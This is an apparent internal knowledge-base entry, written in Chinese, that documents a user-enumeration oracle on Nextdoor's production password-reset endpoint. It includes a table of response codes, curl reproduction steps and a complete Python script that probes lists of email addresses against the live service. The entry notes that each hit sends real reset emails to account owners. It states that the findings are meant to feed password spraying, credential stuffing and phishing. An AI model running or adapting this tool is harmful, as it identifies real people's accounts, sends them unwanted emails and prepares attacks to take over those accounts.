# Nextdoor 生产 samwise /v2/reset_password 匿名账号存在性 oracle

## 一句话
`POST https://auth.nextdoor.com/v2/reset_password` 只凭匿名 `/login/` 下发的设备上下文（DAID/WE），
以 email 一发即可判定该邮箱是否注册 Nextdoor：已注册 → `200 {}`（并真实发信），未注册 → `404 not_found`。
缺字段时 `500` 原样回显 AWS DynamoDB ValidationException + request id。

## 前置条件
- HTTPS 可达 `https://nextdoor.com` 与 `https://auth.nextdoor.com`。
- 无需账号 / 口令 / 会话 / CSRF。
- 唯一凭据：匿名 `GET https://nextdoor.com/login/` 响应 `Set-Cookie` 里的 `DAID`、`WE`。
- `Device-FP: v2<32hex>,v6<WE>,v7<DAID>`，其中 v6/v7 必须与 Cookie 一致，v2 段可随机。
- 本机有 TUN / fake-IP / 全局代理时 `requests` 设 `trust_env=False`，`curl` 加 `--noproxy '*'`。

## 判据表

| 输入 | 状态码 | 响应体 | 结论 |
|---|---|---|---|
| `{"email":"<已注册>"}` | 200 | `{}` | **账号存在**（且真实投递重置邮件） |
| `{"email":"<不存在>"}` | 404 | `{"error":"not_found","error_description":"User not found."}` | **账号不存在** |
| `{"email":...,}` 省略 `state` | 200 / 404 | 同上 | 分叉依旧成立 |
| form 编码 `email=...&state=...` | 200 / 404 | 同上 | 分叉依旧成立 |
| `{"username":"x"}` / `{"phone_number":"+1..."}` / `{}` | 500 | `{"error":"server_error","error_description":"Unable to retrieve user.","error_causes":[{"error":"unknown","error_description":"ValidationException: One or more parameter values were invalid: Condition parameter type does not match schema type\n\tstatus code: 400, request id: <REDACTED>"}]}` | 后端为 DynamoDB，错误处理缺失；**不能当存在性判据** |
| `Content-Type: application/json` 或 `application/vnd.samwise.otp.v1+json` | 415 | 回显 `supported_media_types=["application/x-www-form-urlencoded","application/vnd.samwise/password/reset.v1+json"]` | 媒体类型不对 |
| 同会话约第 8 发 | 429 | `{"error":"too_many_requests",...}`，`Retry-After: 3600` | 限流，该发作废 |

## 复现步骤

### 1) 取匿名设备上下文
```bash
curl.exe -sS -D - -o NUL --noproxy '*' -c cj.txt https://nextdoor.com/login/
# 期望 200，Set-Cookie 里有 DAID=<uuid>、WE=<uuid>
```

### 2) 阴性基线（必须先做）
```bash
HOST=auth.nextdoor.com
DAID=<DAID>; WE=<WE>
curl.exe -sS -D - --noproxy '*' -X POST "https://$HOST/v2/reset_password" \
  -H 'Content-Type: application/vnd.samwise/password/reset.v1+json' \
  -H "Device-ID: $WE" -H "Session-DAID: $DAID" \
  -H "Device-FP: v2$(openssl rand -hex 16),v6$WE,v7$DAID" \
  -H 'Origin: https://nextdoor.com' -H 'Referer: https://nextdoor.com/forgot_password/' \
  -d "{\"email\":\"zz_nouser_$(date +%s)@example.com\",\"state\":\"$DAID\"}"
# 期望 404 {"error":"not_found","error_description":"User not found."}
```

### 3) 判定目标邮箱
把 email 换成待测地址，同一条请求：
- `200` + `{}` → 存在；
- `404` + `not_found` → 不存在；
- `429` / `500` → 不计结论，退避或修参数后重测。

### 4) 正向对照（建议）
用同任务可用的匿名建号链注册一个新邮箱，再打一发应得 `200 {}`，证明 oracle 不是单边返回。

## 脚本

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Nextdoor 生产 samwise /v2/reset_password 匿名账号存在性 oracle
已注册 email -> HTTP 200 {} ; 未注册 email -> HTTP 404 not_found

用法:
    python nextdoor_reset_password_enum.py --email someone@example.com
    python nextdoor_reset_password_enum.py -f emails.txt --delay 8
    python nextdoor_reset_password_enum.py --email x@y.com --form --no-state

注意: 同环境约第 8 发触发 429 (Retry-After: 3600)，429 不计入结论；
      已注册分支会真实向账号主人发送重置邮件。
"""
import argparse, os, sys, time, uuid
import requests

LOGIN = "https://nextdoor.com/login/"
RESET = "https://auth.nextdoor.com/v2/reset_password"
UA = os.environ.get("ARTEX_UA",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
VND = "application/vnd.samwise/password/reset.v1+json"
FORM = "application/x-www-form-urlencoded"


def get_device_ctx(session):
    """匿名 GET /login/，服务端 Set-Cookie: DAID / WE。"""
    r = session.get(LOGIN, timeout=30)
    daid = session.cookies.get("DAID")
    we = session.cookies.get("WE")
    print(f"[*] GET /login/ -> {r.status_code} DAID={daid} WE={we}", flush=True)
    if not daid:
        print("[!] 未拿到 DAID，检查出口/代理/DNS", flush=True)
        sys.exit(2)
    return daid, we


def build_headers(daid, we):
    return {
        "Device-ID": we or "",
        # v2 段可随机；v6<WE> / v7<DAID> 必须与 Cookie 一致
        "Device-FP": f"v2{uuid.uuid4().hex},v6{we or ''},v7{daid}",
        "Session-DAID": daid,
        "Origin": "https://nextdoor.com",
        "Referer": "https://nextdoor.com/forgot_password/",
    }


def probe(session, email, daid, we, use_form=False, with_state=True):
    h = build_headers(daid, we)
    h["Content-Type"] = FORM if use_form else VND
    body = {"email": email}
    if with_state:
        body["state"] = daid
    if use_form:
        return session.post(RESET, data=body, headers=h, timeout=30)
    return session.post(RESET, json=body, headers=h, timeout=30)


def verdict(r):
    """EXISTS / NOT_FOUND / RATE_LIMITED / UNKNOWN"""
    if r.status_code == 200 and r.text.strip() in ("{}", ""):
        return "EXISTS"
    if r.status_code == 404 and "not_found" in r.text:
        return "NOT_FOUND"
    if r.status_code == 429:
        return "RATE_LIMITED"
    return "UNKNOWN"


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--email")
    ap.add_argument("-f", "--file")
    ap.add_argument("--delay", type=float, default=8.0)
    ap.add_argument("--form", action="store_true")
    ap.add_argument("--no-state", action="store_true")
    args = ap.parse_args()

    emails = []
    if args.email:
        emails.append(args.email.strip())
    if args.file:
        with open(args.file, encoding="utf-8") as fh:
            emails += [ln.strip() for ln in fh if ln.strip() and not ln.startswith("#")]
    if not emails:
        ap.error("需要 --email 或 -f")

    s = requests.Session()
    s.trust_env = False  # 有 TUN/全局代理时避免污染；需走代理则改 True 并设 HTTPS_PROXY
    s.headers.update({"User-Agent": UA, "Accept": "*/*"})
    daid, we = get_device_ctx(s)

    for i, email in enumerate(emails):
        try:
            r = probe(s, email, daid, we, args.form, not args.no_state)
            v = verdict(r)
            print(f"[{i+1}/{len(emails)}] {email} -> {r.status_code} {v} "
                  f"RA={r.headers.get('Retry-After')} body={r.text[:300]!r}", flush=True)
            if v == "RATE_LIMITED":
                print("[!] 触发限流，本发不计入结论", flush=True)
                break
        except Exception as exc:
            print(f"[{i+1}] {email} EXC {exc}", flush=True)
        if i != len(emails) - 1:
            time.sleep(args.delay)


if __name__ == "__main__":
    main()
```

## 与既有条目的差异（复用前务必看清）
- KB 798（samwise /v2/token + /v2/reset_password）打的是 **test 环境 `auth.nextdoor-test.com`**，
  其 reset_password 「存在」分支是 `400 invalid_request`，且需要 `client_id` / `redirect_uri`。
  **生产站行为不同**：只要 `email`（+可选 `state`）即得 `200 {}`，多了 `/login/` 匿名 DAID/WE 设备上下文这一前置。
  照抄 798 的判据打生产会得到假阴性。
- KB 821 是生产 `/v2/otp`（204/400 分叉），与本条同一后端的不同通道，可交叉验证账号存在性。

## 影响面
只泄露「该邮箱是否注册在库中」，响应不回显任何掩码手机号/邮箱；价值在于把候选邮箱/号码表压缩成
确认存在的账号名单，供口令喷洒、凭据填充、钓鱼与社工二次利用。按 user enumeration / CWE-204 归类，
不要夸大成批量拖取用户资料。另：500 分支泄露 AWS DynamoDB 后端与 request id，属实现细节泄露。